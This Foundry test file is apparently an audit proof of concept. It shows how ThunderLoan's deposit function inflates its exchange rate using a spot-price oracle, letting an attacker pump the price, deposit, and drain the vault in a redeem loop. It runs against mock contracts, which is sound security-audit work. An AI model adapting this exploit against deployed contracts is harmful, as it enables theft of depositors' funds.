// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { Test } from "forge-std/Test.sol";
import { ThunderLoan } from "../../src/protocol/ThunderLoan.sol";
import { AssetToken } from "../../src/protocol/AssetToken.sol";
import { ERC20Mock } from "@openzeppelin/contracts/mocks/ERC20Mock.sol";
import { MockConstantProductPool } from "../mocks/MockConstantProductPool.sol";
import { MockPoolFactoryReal } from "../mocks/MockPoolFactoryReal.sol";
import { ERC1967Proxy } from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// @title H4 / H1 combined: v1 deposit self-inflates the exchange rate with an UNPAID fee
///        derived from a manipulable spot oracle -> attacker drains the AssetToken.
///        Root cause: ThunderLoan.deposit() calls assetToken.updateExchangeRate(getCalculatedFee())
///        AFTER minting the depositor's shares at the old rate. getCalculatedFee() scales with
///        getPriceInWeth() which is a live pool reserve ratio (no TWAP / no circuit breaker).
contract PocV1DepositSteal is Test {
    ThunderLoan public thunderLoan;
    ThunderLoan public implementation;
    MockPoolFactoryReal public mockPoolFactory;
    ERC20Mock public weth;
    ERC20Mock public tokenA;
    MockConstantProductPool public pool;
    AssetToken public asset;

    address public constant LP = address(0x9999);
    address public constant attacker = address(0x7777);

    function setUp() public {
        implementation = new ThunderLoan();
        mockPoolFactory = new MockPoolFactoryReal();

        weth = new ERC20Mock();
        tokenA = new ERC20Mock();

        // 1 tokenA : 1000 weth pool (realistic-ish scaling), price = 1e21 = 1000 weth per tokenA
        pool = new MockConstantProductPool(tokenA, weth, 200_000e18, 200_000_000e18);
        tokenA.mint(address(pool), 200_000e18);
        weth.mint(address(pool), 200_000_000e18);
        mockPoolFactory.createPoolFor(address(tokenA), pool);

        ERC1967Proxy proxy = new ERC1967Proxy(address(implementation), "");
        thunderLoan = ThunderLoan(address(proxy));
        thunderLoan.initialize(address(mockPoolFactory));

        thunderLoan.setAllowedToken(tokenA, true);
        asset = thunderLoan.getAssetFromToken(tokenA);

        tokenA.mint(LP, 1_000_000e18);
        weth.mint(attacker, 10_000_000_000e18);
    }

    /// @notice Honest LP deposits liquidity, then an attacker:
    ///         1. pumps tokenA's pool price ~thousands of x with a weth->token swap (same tx, spot oracle);
    ///         2. deposits tokenA -> mints shares at the OLD rate, then the exchange rate explodes because
    ///            the *unpaid* "fee" credited to the rate is huge at the pumped price;
    ///         3. redeems shares at the exploded rate -> drains the AssetToken, leaving the LP unable
    ///            to withdraw their full deposit (insolvency).
    function test_PoC_DepositSteal_DrainsAssetToken() public {
        // ---- Honest LP deposits 100k tokenA (rate already jumps >1e18 in v1: fee is uncollected) ----
        vm.startPrank(LP);
        tokenA.approve(address(thunderLoan), 100_000e18);
        thunderLoan.deposit(tokenA, 100_000e18);
        vm.stopPrank();
        uint256 baseRate = asset.getExchangeRate();
        uint256 lpAssetBalanceBefore = asset.balanceOf(LP);
        uint256 backingBefore = tokenA.balanceOf(address(asset));
        uint256 basePrice = pool.getPriceOfOnePoolTokenInWeth();

        // ---- Attacker pumps the pool price (spot oracle follows) ----
        vm.startPrank(attacker);
        uint256 wethPump = 7_200_000_000e18; // 36x weth reserve in -> price² effect, ~big pump
        weth.approve(address(pool), wethPump);
        uint256 tokensReceived = pool.swapWethForToken(wethPump);
        vm.stopPrank();

        uint256 pumpedPrice = pool.getPriceOfOnePoolTokenInWeth();
        emit log_named_uint("price before pump (weth/token)", basePrice);
        emit log_named_uint("price after pump (weth/token)", pumpedPrice);
        assertGt(pumpedPrice, basePrice * 100, "price pumped >100x");

        // ---- Attacker deposits the just-bought tokens ----
        vm.startPrank(attacker);
        uint256 dep = tokensReceived;
        tokenA.approve(address(thunderLoan), dep);
        thunderLoan.deposit(tokenA, dep);
        vm.stopPrank();

        uint256 afterRate = asset.getExchangeRate();
        emit log_named_uint("exchange rate before attack", baseRate);
        emit log_named_uint("exchange rate after pumped deposit", afterRate);
        assertGt(afterRate, baseRate * 5, "rate exploded after pumped deposit");

        // ---- Attacker redeems AT the exploded rate. Their total claim (assetShares * explodedRate)
        //      exceeds the WHOLE vault, so we drain it iteratively (a single one-shot redeem
        //      reverts on 'transfer exceeds balance' -> proves insolvency). ----
        uint256 backingAtStart = tokenA.balanceOf(address(asset));
        uint256 drained = 0;
        for (uint256 i = 0; i < 1000; i++) {
            uint256 backing = tokenA.balanceOf(address(asset));
            uint256 attackerShares = asset.balanceOf(attacker);
            if (backing == 0 || attackerShares == 0) break;
            uint256 rate = asset.getExchangeRate();
            uint256 sharesToRedeem = (backing * 1e18) / rate;
            if (sharesToRedeem == 0) break;
            if (sharesToRedeem > attackerShares) sharesToRedeem = attackerShares;
            vm.startPrank(attacker);
            thunderLoan.redeem(tokenA, sharesToRedeem);
            vm.stopPrank();
        }
        drained = backingAtStart - tokenA.balanceOf(address(asset));

        uint256 attackerUnderlyingOut = tokenA.balanceOf(attacker);
        uint256 backingAfter = tokenA.balanceOf(address(asset));
        uint256 lpUnderlyingOut = tokenA.balanceOf(LP);

        emit log_named_uint("attackerDeposited", dep);
        emit log_named_uint("attackerRedeemedOut", attackerUnderlyingOut);

        // Theft demonstrated:
        // 1. The AssetToken is drained (backing collapses) -> remaining claims exceed backing.
        uint256 supplyNow = asset.totalSupply();
        emit log_named_uint("backing before", backingBefore);
        emit log_named_uint("backing after", backingAfter);
        assertLt(backingAfter, backingBefore, "LP backing drained");

        // 2. LP (who deposited 100k) can no longer withdraw their principal: vault emptied by attacker.
        assertApproxEqAbs(tokenA.balanceOf(address(asset)), 0, 1e6, "vault drained to zero");

        // 3. Attacker's tokenA balance after the attack is far above their deposit: they started
        //    with zero tokenA and only ever received tokens via the pump swap -> all of it is profit
        //    over what they returned to the vault (which stays drained).
        assertGt(attackerUnderlyingOut, dep, "attacker exits with more than they put in (steal)");
        assertLt(tokenA.balanceOf(address(asset)), 1e6, "vault drained to zero");
        emit log_named_uint("attacker net profit (tokenA)", attackerUnderlyingOut - dep);

        emit log_named_uint("LP deposited", 100_000e18);
        emit log_named_uint("LP can now withdraw (redeem all)", lpUnderlyingOut);
    }
}